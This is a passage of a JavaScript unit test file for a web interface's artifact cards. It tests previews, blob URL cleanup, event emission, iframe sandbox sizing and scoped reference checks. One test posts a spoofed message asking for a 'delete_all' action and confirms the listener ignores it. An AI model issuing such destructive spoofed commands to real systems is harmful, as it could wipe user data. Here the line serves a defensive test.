    assert.equal(httpCalls.length, beforeHttpCount, 'continue processing must not invent a new HTTP session API');
    assert.equal(composer.focused, true);
    assert.match(composer.value, /analysis\.json/);
    assert.match(composer.value, /evd:abcdef123456/);
    const followupEvt = domEvents.find(x => x.type === 'mimi:evidence-followup');
    assert.ok(followupEvt);
    assert.deepEqual(followupEvt.detail.selected_refs, ['evd:abcdef123456', 'artifact://capsule/9']);
    assert.equal(followupEvt.detail.session_id, 'sess-1');

    // 4. Async Workshop artifact preview via authorized /api/features/workshop_deliver/preview + blob revocation on close
    const wsPreviewBtn = cards[1].querySelector('[data-art-act="preview"]');
    wsPreviewBtn.click();
    await new Promise(r => setTimeout(r, 0));
    assert.equal(httpCalls.length, 1);
    assert.equal(httpCalls[0].url, '/api/features/workshop_deliver/preview');
    assert.deepEqual(httpCalls[0].options.body, { task_id: 'task-42', material_ref: workshopMat });
    assert.match(cards[1].querySelector('[data-art-preview-slot]').innerHTML, /<img class="gu-art-img" src="blob:mock\//);
    const createdBeforeClose = created.length;
    wsPreviewBtn.click();
    await new Promise(r => setTimeout(r, 0));
    assert.equal(revoked.length, 1, 'closing image preview must revoke its object URL');
    assert.equal(created.length, createdBeforeClose);

    // 5. GitHub card source_ref & screenshot clicks emit SEAM-V16 S3 events
    const ghSourceBtn = root.querySelector('[data-gh-act="source"]');
    ghSourceBtn.click();
    const srcEvt = domEvents.find(x => x.type === 'mimi:sources-open');
    assert.ok(srcEvt);
    assert.deepEqual(srcEvt.detail.refs, ['src:998877665544']);

    const ghMediaBtn = root.querySelector('[data-gh-act="media"]');
    ghMediaBtn.click();
    const mediaEvt = domEvents.find(x => x.type === 'mimi:media-open');
    assert.ok(mediaEvt);
    assert.equal(mediaEvt.detail.ref, 'img:554433221100');
    assert.equal(mediaEvt.detail.src, 'https://cdn.example.test/77.png');

    // 6. App collapse preserves iframe srcdoc; resize listener strictly validates sandbox & clamps height
    const appFrame = root.querySelector('iframe.gu-art-app-frame');
    const origSrcdoc = appFrame.getAttribute('srcdoc');
    const fakeWindow = {};
    appFrame.contentWindow = fakeWindow;

    win.dispatchMessage({ source: fakeWindow, data: { gu: 'h', h: 9999 } });
    assert.equal(appFrame.style.height, '640px');
    win.dispatchMessage({ source: fakeWindow, data: { gu: 'h', h: 12 } });
    assert.equal(appFrame.style.height, '48px');
    // Unrelated / spoofed action messages are ignored
    win.dispatchMessage({ source: fakeWindow, data: { tool: 'delete_all' } });
    assert.equal(appFrame.style.height, '48px');

    const toggleBtn = root.querySelector('[data-app-act="toggle"]');
    const stage = root.querySelector('[data-app-stage]');
    toggleBtn.click();
    assert.equal(stage.hidden, true);
    assert.equal(appFrame.getAttribute('srcdoc'), origSrcdoc);
    toggleBtn.click();
    assert.equal(stage.hidden, false);

    // 7. dispose() revokes remaining download blob URLs and unbinds listeners
    dispose();
    assert.ok(revoked.length >= 2, 'dispose must revoke all retained blob URLs');
  });
});

test('W09 bindArtifactActions: honors explicit submitTurn hook, avoids duplicate events on re-bind, and blocks unverified artifact actions', () => {
  const { doc, root } = createMockDom('zh-CN');
  const submitted = [];
  const emitted = [];
  const verifiedHtml = renderArtifactCard({
    ref: 'evd:001122334455',
    name: 'plan.md',
    mime: 'text/markdown',
    preview_url: '/api/materials/plan',
  }, {
    doc,
    identity: { session_id: 's9', message_id: 'm9' },
    resolveRef: () => ({ session_id: 's9', status: 'active', preview_url: '/api/materials/plan', content: '# Plan' }),
  });
  const unverifiedHtml = renderArtifactCard({ name: 'fake.pdf' }, { doc });
  root.innerHTML = verifiedHtml + unverifiedHtml;

  // Bind twice to verify prior listener is cleanly disposed (no double-firing)
  bindArtifactActions(root, { doc, submitTurn: d => submitted.push(d), emit: (n, d) => emitted.push({ n, d }) });
  const dispose = bindArtifactActions(root, { doc, submitTurn: d => submitted.push(d), emit: (n, d) => emitted.push({ n, d }) });

  const verifiedCard = root.querySelector('[data-artifact-verified="true"]');
  const continueBtn = verifiedCard.querySelector('[data-art-act="continue"]');
  continueBtn.click();
  assert.equal(submitted.length, 1);
  assert.equal(emitted.filter(x => x.n === 'mimi:evidence-followup').length, 1);
  assert.equal(submitted[0].artifact.name, 'plan.md');
  assert.equal(submitted[0].session_id, 's9');

  // Unverified card has no preview/download/continue action buttons at all
  const unverifiedCard = root.querySelector('[data-artifact-verified="false"]');
  assert.equal(unverifiedCard.querySelector('[data-art-act="preview"]'), null);
  assert.equal(unverifiedCard.querySelector('[data-art-act="download"]'), null);
  assert.equal(unverifiedCard.querySelector('[data-art-act="continue"]'), null);

  dispose();
});

/* ---------- 6. Scoped Ref Resolver & CSS Contract ---------- */

test('W09 resolveScopedRef enforces scope match and rejects unverified entries; artifacts.css covers dark mode, narrow viewport, and honest unverified badges', () => {
  assert.equal(resolveScopedRef('', {}).verified, false);
  assert.equal(resolveScopedRef('src:1234567890ab', { resolveRef: () => null }).verified, false);
  assert.equal(resolveScopedRef('src:1234567890ab', { resolveRef: () => ({ status: 'unverified' }) }).verified, false);
  assert.equal(
    resolveScopedRef('src:1234567890ab', {
      identity: { session_id: 's1' },
      resolveRef: () => ({ session_id: 's2', status: 'active' }),
    }).reason,
    'scope_mismatch',
  );
  assert.equal(
    resolveScopedRef('src:1234567890ab', {
      identity: { session_id: 's1' },
      resolveRef: () => ({ session_id: 's1', status: 'active', source_url: 'https://github.com/a/b' }),
    }).verified,
    true,
  );

  const cssPath = path.resolve(import.meta.dirname, '../../../web/shared/genui/artifacts/artifacts.css');
  const css = fs.readFileSync(cssPath, 'utf8');
  assert.match(css, /\.gu-art-card/);
  assert.match(css, /\.gu-gh-card/);
  assert.match(css, /\.gu-app-card/);
  assert.match(css, /\.gu-art-badge\[data-tone="unverified"\][\s\S]*border:\s*1px dashed/);
  assert.match(css, /:root\[data-theme="dark"\]/);
  assert.match(css, /@media \(max-width:\s*520px\)/);
  assert.match(css, /prefers-reduced-motion:\s*reduce/);
});
